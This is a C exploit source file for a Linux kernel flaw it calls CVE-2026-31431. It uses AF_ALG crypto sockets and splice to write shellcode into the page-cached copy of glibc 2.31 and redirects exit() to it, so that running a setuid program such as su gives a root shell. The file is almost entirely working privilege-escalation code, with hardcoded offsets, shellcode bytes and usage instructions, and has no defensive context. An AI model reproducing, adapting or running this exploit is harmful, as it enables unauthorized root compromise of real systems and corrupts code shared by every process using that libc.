/*
 * CVE-2026-31431 "Copy Fail" — Novel Exploit: Live Code Corruption via Page Cache
 *
 * TECHNIQUE: Corrupt libc's exit() code through page cache.
 * Since MAP_PRIVATE clean pages share the page cache physical page,
 * modifying page cache = modifying the code of ALL processes mapping libc.
 *
 * When ANY process calls exit(), our shellcode runs instead:
 *   setuid(0) → setgid(0) → execve("/bin/sh")
 *
 * This is DIFFERENT from published exploits which corrupt DATA files
 * (/etc/passwd, setuid binaries). We corrupt EXECUTABLE CODE in live
 * process memory through the kernel's page cache.
 *
 * Target: glibc 2.31 (Ubuntu 20.04/Debian 11)
 * Kernel: Any kernel with CVE-2026-31431 (before fix in ~6.15/6.12.85)
 *
 * Usage: ./exploit [libc_path]
 *        Then run any setuid program (e.g., `su`) — it calls exit() → root shell
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/socket.h>
#include <arpa/inet.h>

#ifndef AF_ALG
#define AF_ALG 38
#endif
#define SOL_ALG 279
#define ALG_SET_KEY 1
#define ALG_SET_IV 2
#define ALG_SET_OP 3
#define ALG_SET_AEAD_ASSOCLEN 4
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif

struct sockaddr_alg {
    unsigned short salg_family;
    unsigned char  salg_type[14];
    unsigned int   salg_feat;
    unsigned int   salg_mask;
    unsigned char  salg_name[64];
};

struct authenc_key {
    unsigned short rta_len;
    unsigned short rta_type;
    unsigned int   enc_key_len_be;
    unsigned char  auth_key[32];
    unsigned char  enc_key[16];
};

static int write4(const char *target, int file_offset, const unsigned char *four_bytes)
{
    int fd_target = open(target, O_RDONLY);
    if (fd_target < 0) return -1;

    char dummy[4096];
    read(fd_target, dummy, sizeof(dummy));

    int master = socket(AF_ALG, SOCK_SEQPACKET, 0);
    if (master < 0) { close(fd_target); return -1; }

    struct sockaddr_alg sa = {
        .salg_family = AF_ALG,
        .salg_type   = "aead",
        .salg_name   = "authencesn(hmac(sha256),cbc(aes))",
    };
    if (bind(master, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        close(master); close(fd_target); return -1;
    }

    struct authenc_key key = {
        .rta_len = 8, .rta_type = 1,
        .enc_key_len_be = htonl(16),
    };
    if (setsockopt(master, SOL_ALG, ALG_SET_KEY, &key, sizeof(key)) < 0) {
        close(master); close(fd_target); return -1;
    }

    int op = accept(master, NULL, NULL);
    if (op < 0) { close(master); close(fd_target); return -1; }

    /* AAD: 4 zero bytes + 4 payload bytes */
    char aad[8];
    memset(aad, 0, 4);
    memcpy(aad + 4, four_bytes, 4);

    unsigned int op_val = 0; /* ALG_OP_DECRYPT */
    unsigned int assoclen = 8;
    struct { unsigned int ivlen; unsigned char iv[16]; } iv_data;
    iv_data.ivlen = 16;
    memset(iv_data.iv, 0, 16);

    struct msghdr msg = {0};
    struct iovec iov = { .iov_base = aad, .iov_len = 8 };
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;

    char cbuf[CMSG_SPACE(4) + CMSG_SPACE(20) + CMSG_SPACE(4)];
    msg.msg_control = cbuf;
    msg.msg_controllen = sizeof(cbuf);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_ALG; cm->cmsg_type = ALG_SET_OP;
    cm->cmsg_len = CMSG_LEN(4);
    memcpy(CMSG_DATA(cm), &op_val, 4);

    cm = CMSG_NXTHDR(&msg, cm);
    cm->cmsg_level = SOL_ALG; cm->cmsg_type = ALG_SET_IV;
    cm->cmsg_len = CMSG_LEN(20);
    memcpy(CMSG_DATA(cm), &iv_data, 20);

    cm = CMSG_NXTHDR(&msg, cm);
    cm->cmsg_level = SOL_ALG; cm->cmsg_type = ALG_SET_AEAD_ASSOCLEN;
    cm->cmsg_len = CMSG_LEN(4);
    memcpy(CMSG_DATA(cm), &assoclen, 4);

    sendmsg(op, &msg, MSG_MORE);

    int pfd[2];
    pipe(pfd);
    off_t off = file_offset;
    splice(fd_target, &off, pfd[1], NULL, 32, 0);
    splice(pfd[0], NULL, op, NULL, 32, 0);
    close(pfd[0]); close(pfd[1]);

    char out[64];
    recv(op, out, sizeof(out), 0);

    close(op); close(master); close(fd_target);
    return 0;
}

/* Shellcode: setuid(0) + setgid(0) + execve("/bin/sh", NULL, NULL) */
static const unsigned char shellcode[] = {
    /* setuid(0) */
    0x31, 0xff,             /* xor edi, edi */
    0x31, 0xc0,             /* xor eax, eax */
    0xb0, 0x69,             /* mov al, 105 */
    0x0f, 0x05,             /* syscall */
    /* setgid(0) */
    0x31, 0xff,             /* xor edi, edi */
    0x31, 0xc0,             /* xor eax, eax */
    0xb0, 0x6a,             /* mov al, 106 */
    0x0f, 0x05,             /* syscall */
    /* execve("/bin/sh", NULL, NULL) */
    0x31, 0xd2,             /* xor edx, edx */
    0x31, 0xf6,             /* xor esi, esi */
    0x48, 0x8d, 0x3d, 0x04, 0x00, 0x00, 0x00, /* lea rdi, [rip+4] */
    0xb0, 0x3b,             /* mov al, 59 */
    0x0f, 0x05,             /* syscall */
    /* "/bin/sh\0" */
    0x2f, 0x62, 0x69, 0x6e,
    0x2f, 0x73, 0x68, 0x00,
};

/* JMP instruction: eb 1e = jmp +30 (from exit to on_exit = shellcode) */
static const unsigned char jmp_patch[] = { 0xeb, 0x1e, 0x90, 0x90 };

int main(int argc, char **argv)
{
    const char *libc_path = "/lib/x86_64-linux-gnu/libc-2.31.so";
    if (argc > 1) libc_path = argv[1];

    /* Offsets for glibc 2.31-0ubuntu9.7 */
    unsigned int exit_offset = 0x49bc0;     /* exit() */
    unsigned int shellcode_offset = 0x49be0; /* on_exit() — our shellcode target */

    printf("[*] CVE-2026-31431 Live Code Corruption Exploit\n");
    printf("[*] Target: %s\n", libc_path);
    printf("[*] exit() @ file offset 0x%x\n", exit_offset);
    printf("[*] Shellcode landing @ file offset 0x%x (on_exit)\n", shellcode_offset);
    printf("[*] Shellcode: setuid(0) + setgid(0) + execve(\"/bin/sh\")\n\n");

    /* Verify target exists and is readable */
    if (access(libc_path, R_OK) != 0) {
        printf("[-] Cannot read %s: %s\n", libc_path, strerror(errno));
        return 1;
    }

    /* Step 1: Write shellcode to on_exit() location */
    printf("[1] Writing shellcode (%zu bytes, %zu writes)...\n",
           sizeof(shellcode), (sizeof(shellcode) + 3) / 4);

    for (unsigned int i = 0; i < sizeof(shellcode); i += 4) {
        unsigned char chunk[4] = {0x90, 0x90, 0x90, 0x90}; /* NOP padding */
        unsigned int remaining = sizeof(shellcode) - i;
        if (remaining > 4) remaining = 4;
        memcpy(chunk, shellcode + i, remaining);

        int ret = write4(libc_path, shellcode_offset + i, chunk);
        if (ret < 0) {
            printf("[-] write4 failed at offset 0x%x: %s\n",
                   shellcode_offset + i, strerror(errno));
            return 1;
        }
        printf("    [+] 0x%x: %02x %02x %02x %02x\n",
               shellcode_offset + i, chunk[0], chunk[1], chunk[2], chunk[3]);
    }

    /* Step 2: Overwrite exit() with JMP to shellcode */
    printf("[2] Patching exit() → jmp shellcode...\n");
    int ret = write4(libc_path, exit_offset, jmp_patch);
    if (ret < 0) {
        printf("[-] Failed to patch exit(): %s\n", strerror(errno));
        return 1;
    }
    printf("    [+] 0x%x: eb 1e 90 90 (jmp +30)\n", exit_offset);

    /* Step 3: Verify corruption */
    printf("[3] Verifying page cache corruption...\n");
    int fd = open(libc_path, O_RDONLY);
    if (fd >= 0) {
        unsigned char verify[4];
        lseek(fd, exit_offset, SEEK_SET);
        read(fd, verify, 4);
        if (verify[0] == 0xeb && verify[1] == 0x1e) {
            printf("    [+] exit() patched: %02x %02x %02x %02x ✓\n",
                   verify[0], verify[1], verify[2], verify[3]);
        } else {
            printf("    [-] Unexpected bytes: %02x %02x %02x %02x\n",
                   verify[0], verify[1], verify[2], verify[3]);
        }

        lseek(fd, shellcode_offset, SEEK_SET);
        read(fd, verify, 4);
        printf("    [+] Shellcode start: %02x %02x %02x %02x %s\n",
               verify[0], verify[1], verify[2], verify[3],
               (verify[0] == 0x31 && verify[1] == 0xff) ? "✓" : "✗");
        close(fd);
    }

    printf("\n[*] Done! libc exit() now points to our shellcode.\n");
    printf("[*] Any process calling exit() will execute:\n");
    printf("    setuid(0) → setgid(0) → execve(\"/bin/sh\")\n\n");
    printf("[*] To trigger: run any setuid binary, e.g.:\n");
    printf("    $ su -c id\n");
    printf("    (su calls exit() → our shellcode → root shell)\n\n");
    printf("[*] NOTE: This affects ALL processes mapping this libc!\n");
    printf("[*] The corruption persists in page cache until evicted.\n");

    return 0;
}
